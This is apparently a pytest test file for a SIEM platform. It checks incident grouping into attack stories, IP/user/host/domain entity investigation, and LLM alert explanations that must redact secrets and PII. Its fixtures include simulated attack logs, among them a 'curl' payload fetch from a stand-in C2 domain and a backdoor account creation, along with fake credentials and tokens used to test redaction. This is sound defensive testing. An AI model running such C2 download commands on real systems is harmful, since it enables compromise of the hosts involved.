"""Tests for US-012: Incident grouping/storytelling (F1.1), Entity investigation (F1.2), and Explain Alert/Incident (F1.3)."""

from __future__ import annotations

import base64
import gzip
import json
from datetime import datetime, timedelta, timezone
from typing import Any

import httpx
import pyotp
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import NameOID
from fastapi.testclient import TestClient

from siem.agent_api import create_agent_app
from siem.auth import UserRole, create_user
from siem.ca import InternalCA
from siem.dashboard_api import create_dashboard_app
from siem.detection import Alert, Rule, RuleStatus
from siem.incidents import group_alerts_into_incidents
from siem.schema import Action, Category, DeviceInfo, DeviceOS, NormalizedEvent, ProcessInfo, Severity
from siem.storage import Storage


def _make_csr(common_name: str = "pending") -> str:
    key = ec.generate_private_key(ec.SECP256R1())
    csr = (
        x509.CertificateSigningRequestBuilder()
        .subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, common_name)]))
        .sign(key, hashes.SHA256())
    )
    return csr.public_bytes(serialization.Encoding.PEM).decode("utf-8")


def _enroll_device(
    agent_client: TestClient,
    storage: Storage,
    *,
    hostname: str,
    os_name: DeviceOS,
    tenant_id: str = "default",
    now: datetime,
) -> tuple[str, str]:
    token, _ = storage.create_enrolment_token(tenant_id=tenant_id, now=now)
    res = agent_client.post(
        "/v1/enroll",
        json={
            "token": token,
            "csr": _make_csr(hostname),
            "hostname": hostname,
            "os": str(os_name),
        },
    )
    assert res.status_code == 201
    body = res.json()
    b64_cert = base64.b64encode(body["certificate"].encode("utf-8")).decode("ascii")
    return body["device_id"], b64_cert


def _login(client: TestClient, user: dict[str, str], now: datetime) -> dict[str, str]:
    client.cookies.clear()
    res = client.post(
        "/v1/auth/login",
        json={"username": user["username"], "password": user["password"]},
    )
    assert res.status_code == 200
    code = pyotp.TOTP(user["totp_secret"]).at(now)
    mfa = client.post(
        "/v1/auth/mfa",
        json={"challenge_token": res.json()["challenge_token"], "code": code},
    )
    assert mfa.status_code == 200
    return {"X-CSRF-Token": mfa.json()["csrf_token"]}


def _mk_user(storage: Storage, username: str, role: UserRole, tenant_id: str = "default") -> dict[str, str]:
    pw = f"{username}-P@ssw0rd!"
    rec = create_user(storage, username, pw, role, tenant_id=tenant_id)
    return {"username": username, "password": pw, "totp_secret": rec["totp_secret"]}


def _setup(
    now: datetime, *, llm_client: httpx.Client | None = None
) -> tuple[Storage, InternalCA, TestClient, TestClient]:
    storage = Storage(":memory:")
    ca = InternalCA(now=now)
    agent_app = create_agent_app(storage, ca, clock=lambda: now, trust_client_cert_header=True)
    dash_app = create_dashboard_app(storage, clock=lambda: now, llm_client=llm_client)
    return (
        storage,
        ca,
        TestClient(agent_app),
        TestClient(dash_app, base_url="https://testserver"),
    )


def _ingest_gzip(
    agent_client: TestClient, cert_b64: str, source_tag: str, records: list[dict[str, Any]]
) -> None:
    raw = json.dumps(records).encode("utf-8")
    res = agent_client.post(
        "/v1/ingest",
        content=gzip.compress(raw),
        headers={
            "X-Client-Cert": cert_b64,
            "X-SIEM-Source": source_tag,
            "Content-Encoding": "gzip",
        },
    )
    assert res.status_code == 202


def test_50_attack_chain_alerts_merge_into_one_incident_with_ordered_story() -> None:
    now = datetime(2026, 12, 13, 9, 0, 0, tzinfo=timezone.utc)
    storage, _, _, dash_client = _setup(now)
    analyst = _mk_user(storage, "analyst1", UserRole.ANALYST)
    headers = _login(dash_client, analyst, now)

    tactics_and_techs = [
        ("Initial Access", "T1078"),
        ("Execution", "T1059.001"),
        ("Persistence", "T1136.001"),
        ("Privilege Escalation", "T1098.007"),
        ("Defense Evasion", "T1070"),
        ("Credential Access", "T1110.001"),
        ("Discovery", "T1082"),
        ("Lateral Movement", "T1021"),
        ("Collection", "T1560"),
        ("Exfiltration", "T1041"),
    ]

    events: list[NormalizedEvent] = []
    alerts: list[Alert] = []
    for idx in range(50):
        step_time = now + timedelta(seconds=idx * 30)
        tactic, tech = tactics_and_techs[idx % len(tactics_and_techs)]
        dev_num = (idx // 10) + 1
        host = f"srv-{dev_num:02d}"
        dev_id = f"dev-000{dev_num}"
        ev = NormalizedEvent(
            event_id=f"ev-chain-{idx:03d}",
            tenant_id="default",
            event_time=step_time,
            ingest_time=step_time,
            device=DeviceInfo(id=dev_id, hostname=host, os=DeviceOS.LINUX, tenant_id="default"),
            source="sshd",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_SUCCESS,
            user="alice",
            src_ip="203.0.113.77",
            severity=Severity.MEDIUM,
            message=f"Chain step {idx} ({tactic})",
            raw=f"raw step {idx}",
        )
        storage.insert_event(ev)
        events.append(ev)

        al = Alert(
            alert_id=f"alt-chain-{idx:03d}",
            tenant_id="default",
            rule_id=f"CHAIN-{idx:02d}",
            rule_title=f"{tactic} step {idx}",
            attack_ids=[tech],
            severity=Severity.CRITICAL if idx == 49 else Severity.HIGH,
            device_id=dev_id,
            device_hostname=host,
            device_os=DeviceOS.LINUX,
            user="alice",
            group_key=f"chain-{idx}",
            first_seen=step_time,
            last_seen=step_time,
            event_ids=[ev.event_id],
        )
        storage.upsert_alert(al)
        alerts.append(al)

    incidents = group_alerts_into_incidents(storage, alerts, events=events, now=now + timedelta(minutes=25))
    assert len(incidents) == 1

    res = dash_client.get("/v1/incidents", headers=headers)
    assert res.status_code == 200
    items = res.json()["items"]
    assert len(items) == 1
    inc = items[0]
    assert inc["alert_count"] == 50
    assert inc["severity"] == "critical"
    assert "->" in inc["story_text"]

    detail_res = dash_client.get(f"/v1/incidents/{inc['id']}", headers=headers)
    assert detail_res.status_code == 200
    detail = detail_res.json()
    timeline = detail["timeline"]
    assert len(timeline) == 50
    timestamps = [step["timestamp"] for step in timeline]
    assert timestamps == sorted(timestamps)
    assert timeline[0]["event_ids"] == ["ev-chain-000"]
    assert timeline[49]["event_ids"] == ["ev-chain-049"]
    assert any(e["type"] == "ip" and e["value"] == "203.0.113.77" for e in detail["entities"])
    assert any(e["type"] == "user" and e["value"] == "alice" for e in detail["entities"])


def test_ingest_auto_groups_story_and_respects_tenant_grouping_window() -> None:
    now = datetime(2026, 12, 13, 10, 0, 0, tzinfo=timezone.utc)
    storage, _, agent_client, dash_client = _setup(now)
    storage.create_tenant("acme", "Acme Corp", grouping_window_minutes=60, now=now)
    mssp = _mk_user(storage, "mssp1", UserRole.MSSP_ADMIN, tenant_id="default")
    headers = _login(dash_client, mssp, now)

    dev_id, cert = _enroll_device(
        agent_client, storage, hostname="acme-web-01", os_name=DeviceOS.LINUX, tenant_id="acme", now=now
    )

    # 10 failed logins -> R002, then 1 success -> R003, then useradd -> R004 (within 5 min)
    recs: list[dict[str, Any]] = []
    for i in range(10):
        ts = int((now - timedelta(minutes=4) + timedelta(seconds=i)).timestamp() * 1_000_000)
        recs.append(
            {
                "__REALTIME_TIMESTAMP": str(ts),
                "__CURSOR": f"c-fail-{i}",
                "SYSLOG_IDENTIFIER": "sshd",
                "PRIORITY": "4",
                "MESSAGE": "Failed password for invalid user admin from 1.2.3.4 port 55123 ssh2",
            }
        )
    recs.append(
        {
            "__REALTIME_TIMESTAMP": str(int((now - timedelta(minutes=3)).timestamp() * 1_000_000)),
            "__CURSOR": "c-ok-1",
            "SYSLOG_IDENTIFIER": "sshd",
            "PRIORITY": "5",
            "MESSAGE": "Accepted password for admin from 1.2.3.4 port 55124 ssh2",
        }
    )
    recs.append(
        {
            "__REALTIME_TIMESTAMP": str(int((now - timedelta(minutes=2)).timestamp() * 1_000_000)),
            "__CURSOR": "c-add-1",
            "SYSLOG_IDENTIFIER": "useradd",
            "PRIORITY": "5",
            "MESSAGE": "new user: name=backdoor, UID=1009, GID=1009, home=/home/backdoor, shell=/bin/bash",
        }
    )
    _ingest_gzip(agent_client, cert, "linux.journald", recs)

    inc_res = dash_client.get("/v1/incidents?tenant_id=acme", headers=headers)
    assert inc_res.status_code == 200
    assert len(inc_res.json()["items"]) == 1
    story = inc_res.json()["items"][0]["story_text"]
    assert "Brute force from 1.2.3.4" in story
    assert "Successful login as admin" in story
    assert "New account created (backdoor)" in story

    # Alert 90m later (>60m window) creates a second incident
    later_alert = Alert(
        alert_id="alt-late-90m",
        tenant_id="acme",
        rule_id="R006",
        rule_title="PowerShell encoded command",
        attack_ids=["T1059.001"],
        severity=Severity.HIGH,
        device_id=dev_id,
        device_hostname="acme-web-01",
        device_os=DeviceOS.LINUX,
        user="admin",
        group_key=f"{dev_id}|admin",
        first_seen=now + timedelta(minutes=90),
        last_seen=now + timedelta(minutes=90),
        event_ids=[],
    )
    storage.upsert_alert(later_alert)
    group_alerts_into_incidents(storage, [later_alert], now=now + timedelta(minutes=90))
    assert len(dash_client.get("/v1/incidents?tenant_id=acme", headers=headers).json()["items"]) == 2

    # Expand tenant grouping_window_minutes to 180 and verify a 120m-apart alert joins the later incident
    patch_res = dash_client.patch(
        "/v1/tenants/acme",
        json={"grouping_window_minutes": 180},
        headers=headers,
    )
    assert patch_res.status_code == 200
    assert patch_res.json()["grouping_window_minutes"] == 180

    win_alert = Alert(
        alert_id="alt-within-180m",
        tenant_id="acme",
        rule_id="R001",
        rule_title="Audit log cleared",
        attack_ids=["T1685.005"],
        severity=Severity.CRITICAL,
        device_id=dev_id,
        device_hostname="acme-web-01",
        device_os=DeviceOS.LINUX,
        user="admin",
        group_key=dev_id,
        first_seen=now + timedelta(minutes=210),
        last_seen=now + timedelta(minutes=210),
        event_ids=[],
    )
    storage.upsert_alert(win_alert)
    group_alerts_into_incidents(storage, [win_alert], now=now + timedelta(minutes=210))
    # Still 2 incidents because alt-within-180m merged into the 90m incident!
    assert len(dash_client.get("/v1/incidents?tenant_id=acme", headers=headers).json()["items"]) == 2


def test_incident_merge_split_and_tenant_isolation() -> None:
    now = datetime(2026, 12, 13, 11, 0, 0, tzinfo=timezone.utc)
    storage, _, _, dash_client = _setup(now)
    storage.create_tenant("tenant-a", "Tenant A", now=now)
    storage.create_tenant("tenant-b", "Tenant B", now=now)
    user_a = _mk_user(storage, "admin-a", UserRole.TENANT_ADMIN, tenant_id="tenant-a")
    user_b = _mk_user(storage, "admin-b", UserRole.TENANT_ADMIN, tenant_id="tenant-b")

    a1 = Alert(
        alert_id="alt-a1",
        tenant_id="tenant-a",
        rule_id="R004",
        rule_title="Account created",
        attack_ids=["T1136.001"],
        severity=Severity.MEDIUM,
        device_id="dev-a1",
        device_hostname="host-a1",
        device_os=DeviceOS.LINUX,
        target_user="u1",
        group_key="a1",
        first_seen=now,
        last_seen=now,
    )
    a2 = Alert(
        alert_id="alt-a2",
        tenant_id="tenant-a",
        rule_id="R006",
        rule_title="PowerShell encoded command",
        attack_ids=["T1059.001"],
        severity=Severity.HIGH,
        device_id="dev-a2",
        device_hostname="host-a2",
        device_os=DeviceOS.WINDOWS,
        user="u2",
        group_key="a2",
        first_seen=now + timedelta(minutes=5),
        last_seen=now + timedelta(minutes=5),
    )
    storage.upsert_alert(a1)
    storage.upsert_alert(a2)
    inc1 = group_alerts_into_incidents(storage, [a1], now=now)[0]
    inc2 = group_alerts_into_incidents(storage, [a2], now=now + timedelta(minutes=5))[0]
    assert inc1["id"] != inc2["id"]

    # Tenant B cannot read or merge Tenant A's incidents
    hdr_b = _login(dash_client, user_b, now)
    assert dash_client.get(f"/v1/incidents/{inc1['id']}", headers=hdr_b).status_code == 404
    assert (
        dash_client.get(f"/v1/incidents?tenant_id=tenant-a", headers=hdr_b).status_code == 403
    )

    # Tenant A merges inc2 into inc1
    hdr_a = _login(dash_client, user_a, now)
    m_res = dash_client.post(
        f"/v1/incidents/{inc1['id']}/merge",
        json={"source_ids": [inc2["id"]]},
        headers=hdr_a,
    )
    assert m_res.status_code == 200
    merged = m_res.json()
    assert set(merged["alert_ids"]) == {"alt-a1", "alt-a2"}
    assert merged["severity"] == "high"
    assert dash_client.get(f"/v1/incidents/{inc2['id']}", headers=hdr_a).status_code == 404

    # Split alt-a2 back out
    s_res = dash_client.post(
        f"/v1/incidents/{inc1['id']}/split",
        json={"alert_ids": ["alt-a2"], "title": "Split PowerShell Incident"},
        headers=hdr_a,
    )
    assert s_res.status_code == 200
    split_body = s_res.json()
    assert split_body["source_incident"]["alert_ids"] == ["alt-a1"]
    assert split_body["new_incident"]["alert_ids"] == ["alt-a2"]
    assert split_body["new_incident"]["title"] == "Split PowerShell Incident"

    audits = storage.list_audit_logs(tenant_id="tenant-a")
    actions = {a["action"] for a in audits}
    assert "incident.merge" in actions
    assert "incident.split" in actions


def test_entity_investigation_ip_user_host_with_geo_intel_asset_peers_and_timeline() -> None:
    now = datetime(2026, 12, 13, 12, 0, 0, tzinfo=timezone.utc)
    storage, _, _, dash_client = _setup(now)
    storage.create_tenant("tenant-x", "Tenant X", now=now)
    analyst = _mk_user(storage, "analyst-x", UserRole.ANALYST, tenant_id="tenant-x")
    other_analyst = _mk_user(storage, "analyst-def", UserRole.ANALYST, tenant_id="default")

    storage.upsert_asset(
        tenant_id="tenant-x",
        hostname="dc-prod-01",
        ips=["10.20.30.40"],
        owner="alice",
        os="windows",
        asset_type="server",
        environment="prod",
        criticality=5,
        tags=["domain-controller"],
        holds_personal_data=True,
        now=now,
    )
    storage.upsert_ioc(
        tenant_id="tenant-x",
        indicator_type="ip",
        indicator="203.0.113.50",
        source="AbuseIPDB",
        confidence=95,
        tags=["bruteforce"],
        now=now,
    )

    ev1 = NormalizedEvent(
        event_id="ev-ent-1",
        tenant_id="tenant-x",
        event_time=now - timedelta(minutes=10),
        ingest_time=now,
        device=DeviceInfo(id="dev-x1", hostname="dc-prod-01", os=DeviceOS.WINDOWS, tenant_id="tenant-x"),
        source="Security",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_FAILED,
        user="alice",
        src_ip="203.0.113.50",
        severity=Severity.HIGH,
        message="Failed login for alice from 203.0.113.50",
        raw="raw-1",
    )
    ev2 = NormalizedEvent(
        event_id="ev-ent-2",
        tenant_id="tenant-x",
        event_time=now - timedelta(minutes=5),
        ingest_time=now,
        device=DeviceInfo(id="dev-x1", hostname="dc-prod-01", os=DeviceOS.WINDOWS, tenant_id="tenant-x"),
        source="Security",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_SUCCESS,
        user="alice",
        src_ip="203.0.113.50",
        severity=Severity.MEDIUM,
        message="Successful login for alice from 203.0.113.50",
        raw="raw-2",
    )
    storage.insert_event(ev1)
    storage.insert_event(ev2)

    al = Alert(
        alert_id="alt-ent-1",
        tenant_id="tenant-x",
        rule_id="R003",
        rule_title="Failed logins followed by success",
        attack_ids=["T1078"],
        severity=Severity.CRITICAL,
        device_id="dev-x1",
        device_hostname="dc-prod-01",
        device_os=DeviceOS.WINDOWS,
        user="alice",
        group_key="dev-x1|alice",
        first_seen=now - timedelta(minutes=5),
        last_seen=now - timedelta(minutes=5),
        event_ids=[ev1.event_id, ev2.event_id],
        metadata={"src_ip": "203.0.113.50"},
    )
    storage.upsert_alert(al)
    group_alerts_into_incidents(storage, [al], events=[ev1, ev2], now=now)

    headers_x = _login(dash_client, analyst, now)
    ip_res = dash_client.get("/v1/entities/ip/203.0.113.50", headers=headers_x)
    assert ip_res.status_code == 200
    ip_body = ip_res.json()
    assert ip_body["summary"]["event_count"] == 2
    assert ip_body["summary"]["alert_count"] == 1
    assert ip_body["summary"]["incident_count"] == 1
    assert ip_body["geo"]["country"] == "CN"
    assert ip_body["intel_verdict"]["verdict"] == "malicious"
    assert ip_body["intel_verdict"]["max_confidence"] == 95
    assert ip_body["top_peers"]["users"][0]["value"] == "alice"
    assert ip_body["top_peers"]["hosts"][0]["value"] == "dc-prod-01"

    tl_res = dash_client.get("/v1/entities/ip/203.0.113.50/timeline", headers=headers_x)
    assert tl_res.status_code == 200
    assert tl_res.json()["total"] == 3  # 2 events + 1 alert

    user_res = dash_client.get("/v1/entities/user/alice", headers=headers_x)
    assert user_res.status_code == 200
    assert user_res.json()["asset_info"]["hostname"] == "dc-prod-01"
    assert user_res.json()["top_peers"]["ips"][0]["value"] == "203.0.113.50"

    host_res = dash_client.get("/v1/entities/host/dc-prod-01", headers=headers_x)
    assert host_res.status_code == 200
    assert host_res.json()["asset_info"]["criticality"] == 5

    # Default-tenant analyst sees zero events/alerts/IOCs for tenant-x entity
    headers_def = _login(dash_client, other_analyst, now)
    iso_res = dash_client.get("/v1/entities/ip/203.0.113.50", headers=headers_def)
    assert iso_res.status_code == 200
    assert iso_res.json()["summary"]["event_count"] == 0
    assert iso_res.json()["intel_verdict"]["verdict"] == "unknown"


def test_explain_alert_and_incident_redacts_secrets_and_caches(monkeypatch: Any) -> None:
    now = datetime(2026, 12, 13, 13, 0, 0, tzinfo=timezone.utc)
    captured_requests: list[dict[str, Any]] = []

    def _mock_llm(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        captured_requests.append(body)
        return httpx.Response(
            200,
            json={
                "response": json.dumps(
                    {
                        "why_fired": "Mock LLM: Encoded PowerShell ran after failed logins.",
                        "severity_reasoning": "High criticality host elevated severity.",
                        "benign_causes": ["Deployment automation"],
                        "next_steps": ["Rotate exposed credentials", "Inspect host process tree"],
                    }
                )
            },
        )

    mock_client = httpx.Client(transport=httpx.MockTransport(_mock_llm))
    storage, _, _, dash_client = _setup(now, llm_client=mock_client)
    analyst = _mk_user(storage, "analyst-exp", UserRole.ANALYST)
    headers = _login(dash_client, analyst, now)

    ev = NormalizedEvent(
        event_id="ev-sec-1",
        tenant_id="default",
        event_time=now,
        ingest_time=now,
        device=DeviceInfo(id="dev-s1", hostname="app-01", os=DeviceOS.WINDOWS, tenant_id="default"),
        source="Security",
        category=Category.PROCESS,
        action=Action.PROCESS_STARTED,
        user="ops@corp.example.com",
        src_ip="198.51.100.10",
        process=ProcessInfo(
            command_line=(
                "powershell.exe --password SuperSecretPassword123 "
                "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload123.sig456789 "
                "api_key=sk_live_secret_987654321"
            )
        ),
        severity=Severity.HIGH,
        message=(
            "User ops@corp.example.com ran script with Aadhaar 1234 5678 9012 "
            "PAN ABCDE1234F password=TopSecretValue!"
        ),
        raw=(
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAsomething\n-----END RSA PRIVATE KEY----- "
            "token=ghp_1234567890abcdefghijklmnop"
        ),
    )
    storage.insert_event(ev)

    al = Alert(
        alert_id="alt-sec-1",
        tenant_id="default",
        rule_id="R006",
        rule_title="PowerShell encoded command",
        attack_ids=["T1059.001", "T1027.010"],
        severity=Severity.HIGH,
        device_id="dev-s1",
        device_hostname="app-01",
        device_os=DeviceOS.WINDOWS,
        user="ops@corp.example.com",
        group_key="dev-s1|ops",
        first_seen=now,
        last_seen=now,
        event_ids=[ev.event_id],
    )
    storage.upsert_alert(al)
    inc = group_alerts_into_incidents(storage, [al], events=[ev], now=now)[0]

    # 1) Offline template fallback (no SIEM_LLM_URL)
    monkeypatch.delenv("SIEM_LLM_URL", raising=False)
    tmpl_res = dash_client.post(f"/v1/alerts/{al.alert_id}/explain", headers=headers)
    assert tmpl_res.status_code == 200
    tmpl_body = tmpl_res.json()
    assert tmpl_body["source"] == "template"
    assert tmpl_body["cached"] is False
    assert "R006" in tmpl_body["why_fired"]
    preview_blob = json.dumps(tmpl_body["redacted_preview"])
    for leaked in (
        "SuperSecretPassword123",
        "eyJhbGciOiJIUzI1NiJ9",
        "sk_live_secret_987654321",
        "ops@corp.example.com",
        "1234 5678 9012",
        "ABCDE1234F",
        "TopSecretValue!",
        "MIIEowIBAAKCAQEAsomething",
        "ghp_1234567890abcdefghijklmnop",
    ):
        assert leaked not in preview_blob
        assert leaked not in tmpl_body["why_fired"]

    # Second call with same config hits cache
    cached_res = dash_client.post(f"/v1/alerts/{al.alert_id}/explain", headers=headers)
    assert cached_res.status_code == 200
    assert cached_res.json()["cached"] is True

    # 2) Local LLM configured: assert secrets/PII are stripped from outbound HTTP request
    monkeypatch.setenv("SIEM_LLM_URL", "http://localhost:11434")
    ai_res = dash_client.post(f"/v1/alerts/{al.alert_id}/explain", headers=headers)
    assert ai_res.status_code == 200
    ai_body = ai_res.json()
    assert ai_body["source"] == "ai"
    assert ai_body["cached"] is False
    assert len(captured_requests) == 1
    sent_prompt = json.dumps(captured_requests[0])
    for leaked in (
        "SuperSecretPassword123",
        "eyJhbGciOiJIUzI1NiJ9",
        "sk_live_secret_987654321",
        "ops@corp.example.com",
        "1234 5678 9012",
        "ABCDE1234F",
        "TopSecretValue!",
        "MIIEowIBAAKCAQEAsomething",
        "ghp_1234567890abcdefghijklmnop",
    ):
        assert leaked not in sent_prompt
    assert "[REDACTED_SECRET]" in sent_prompt
    assert "[REDACTED_EMAIL]" in sent_prompt
    assert "[REDACTED_AADHAAR]" in sent_prompt
    assert "[REDACTED_PAN]" in sent_prompt
    assert "[REDACTED_PRIVATE_KEY]" in sent_prompt

    # Calling again uses cache without another LLM request
    ai_cached = dash_client.post(f"/v1/alerts/{al.alert_id}/explain", headers=headers)
    assert ai_cached.status_code == 200
    assert ai_cached.json()["cached"] is True
    assert len(captured_requests) == 1

    # 3) Explain incident also works and redacts outbound payload
    inc_ai = dash_client.post(f"/v1/incidents/{inc['id']}/explain", headers=headers)
    assert inc_ai.status_code == 200
    assert inc_ai.json()["source"] == "ai"
    assert len(captured_requests) == 2
    assert "SuperSecretPassword123" not in json.dumps(captured_requests[1])


def test_explain_llm_error_falls_back_to_template_and_domain_hash_entities(
    monkeypatch: Any,
) -> None:
    now = datetime(2026, 12, 13, 14, 0, 0, tzinfo=timezone.utc)
    failing_client = httpx.Client(
        transport=httpx.MockTransport(lambda _req: httpx.Response(503, text="unavailable"))
    )
    storage, _, _, dash_client = _setup(now, llm_client=failing_client)
    analyst = _mk_user(storage, "analyst-fb", UserRole.ANALYST)
    headers = _login(dash_client, analyst, now)

    storage.upsert_asset(
        tenant_id="default",
        hostname="db-pii-01",
        criticality=5,
        holds_personal_data=True,
        now=now,
    )
    sha = "a" * 64
    storage.upsert_ioc(
        tenant_id="default",
        indicator_type="domain",
        indicator="c2.bad.example",
        source="OTX",
        confidence=92,
        now=now,
    )
    ev = NormalizedEvent(
        event_id="ev-dom-1",
        tenant_id="default",
        event_time=now,
        ingest_time=now,
        device=DeviceInfo(id="dev-db1", hostname="db-pii-01", os=DeviceOS.LINUX, tenant_id="default"),
        source="auditd",
        category=Category.PROCESS,
        action=Action.PROCESS_STARTED,
        user="svc",
        object_name="c2.bad.example",
        severity=Severity.MEDIUM,
        message=f"curl https://c2.bad.example/payload sha256={sha}",
        raw=f"curl https://c2.bad.example/payload sha256={sha}",
    )
    storage.insert_event(ev)
    al = Alert(
        alert_id="alt-dom-1",
        tenant_id="default",
        rule_id="R004",
        rule_title="Account created",
        attack_ids=["T1136.001"],
        severity=Severity.MEDIUM,  # unboosted medium -> should become high once on criticality=5 asset
        device_id="dev-db1",
        device_hostname="db-pii-01",
        device_os=DeviceOS.LINUX,
        target_user="svc",
        group_key="dev-db1|svc",
        first_seen=now,
        last_seen=now,
        event_ids=[ev.event_id],
    )
    storage.upsert_alert(al)
    inc = group_alerts_into_incidents(storage, [al], events=[ev], now=now)[0]
    assert inc["severity"] == "high"

    monkeypatch.setenv("SIEM_LLM_URL", "http://localhost:11434")
    res = dash_client.post(f"/v1/alerts/{al.alert_id}/explain", headers=headers)
    assert res.status_code == 200
    assert res.json()["source"] == "template"

    dom_res = dash_client.get("/v1/entities/domain/c2.bad.example", headers=headers)
    assert dom_res.status_code == 200
    assert dom_res.json()["intel_verdict"]["verdict"] == "malicious"
    assert dom_res.json()["summary"]["event_count"] == 1

    hash_res = dash_client.get(f"/v1/entities/hash/{sha}", headers=headers)
    assert hash_res.status_code == 200
    assert hash_res.json()["summary"]["event_count"] == 1

